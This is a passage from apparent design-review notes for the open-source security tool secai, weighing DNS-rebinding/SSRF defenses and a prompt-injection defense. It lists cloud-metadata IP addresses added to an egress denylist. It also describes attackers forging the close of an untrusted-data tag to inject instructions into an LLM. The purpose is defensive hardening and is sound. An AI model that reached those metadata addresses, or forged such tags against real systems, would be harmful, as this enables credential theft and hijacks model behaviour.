network behind a dedicated egress proxy enforcing a domain/CIDR allowlist.

**Two ADRs compared against secai, with concrete outcomes:**

- **ADR-002, "pin at dial time"** (a URL decision is not enough since DNS can change between the
  check and the real connection, so the dialer re-resolves and connects only to the address it just
  compared): checked against every place secai makes a real outbound connection. Module 5's target
  HTTP client (`secai/_http_client.py`) only ever accepts a bare path on a fixed `base_url`, never a
  host, so there is no hostname to re-resolve at all - a stronger guarantee than pinning, by
  construction. The Docker target network (`secai/http_target.py`, `secai/dynamic_scan.py`) is
  `--internal` with no gateway, so DNS rebinding to an external address has no route out regardless.
  The one place the idea genuinely applies: `secai/settings.py`'s `check_base_url` validates a custom
  LLM-provider endpoint once, when the user saves it, and that endpoint's DNS name is outside secai's
  control - between that save and any later call (the process may run for a long time as a web
  server) the name could be repointed to a link-local or cloud-metadata address. **Implemented**:
  `secai/network_guard.py` (`PinnedTransport`, `resolve_checked`, `is_unsafe_endpoint`), wired into
  `OpenAICompatLLM` (`secai/providers.py`) as the `openai.OpenAI` client's `httpx` transport - it
  re-resolves and re-validates the host immediately before every real request, then dials exactly the
  address just compared (via `httpx`'s documented IP-rewrite + `Host` header + `sni_hostname`
  extension pattern), closing the window a one-time check at Settings-save time leaves open. Also
  widened `check_base_url`'s existing literal-IP denylist with three cloud-metadata singletons ARTEX's
  own egress-guard denies that `ipaddress`'s `is_link_local`/`is_multicast`/`is_unspecified` do not
  catch: Alibaba Cloud (`100.100.100.200`, inside the CGNAT range, not link-local), Azure's wire
  server (`168.63.129.16`), AWS's IMDSv2 IPv6 alias (`fd00:ec2::254`, unique-local, not link-local).
  `check_base_url` itself still does not resolve a DNS *name* (only an IP literal typed directly) -
  doing that synchronously inside a settings validator would need a real DNS lookup inside
  `test_good_base_urls` (`https://api.example.com/v1/` is expected to pass offline), and would not
  close the TOCTOU window anyway since the real gap is a later call, not the save step - exactly why
  the dial-time transport, not the one-time validator, is the right place for this check. Tests:
  `tests/test_network_guard.py` (simulated DNS via monkeypatched `socket.getaddrinfo`, no real
  network I/O).
- **ADR-001, "nonce-tagged untrusted output"** (tool output framed with a per-run nonce instead of a
  fixed marker, so the model can tell a genuine boundary from a forged one): **read, not applied**.
  secai's `wrap_artifact` (`secai/llm.py`) already defends the same attack (an attacker making content
  look like it closed the untrusted-data tag) with a different mechanism - a regex defuses any literal
  occurrence of an opening/closing artifact tag inside untrusted content with a zero-width space
  before the model ever sees it, so the defense does not depend on the model recognizing anything,
  nonce or not. Giving the tag a per-run random name would require the model to be told that name (via
  `UNTRUSTED_NOTE`, prepended to nearly every system prompt) to gain any real benefit over the current
  mechanism, and secai is itself open-source: an attacker who has read `secai/llm.py` already knows
  the exact defusing regex, so a random suffix on the tag name raises no real bar against a motivated
  attacker, while renaming the tag format breaks the literal `<artifact name="...">...</artifact>`
  string that five existing test files parse directly (`tests/test_module5_audit.py`,
  `tests/test_dynamic_scan.py`, `tests/test_pr_tiering.py`, `tests/test_verify.py`,
  `tests/test_milestone_scoring.py`). Conclusion: the idea is sound for a scheme where the model must
  be told a shared secret to tell real framing from fake, but does not add measurable security margin
  on top of secai's existing deterministic, code-side neutralization - not worth the blast radius.
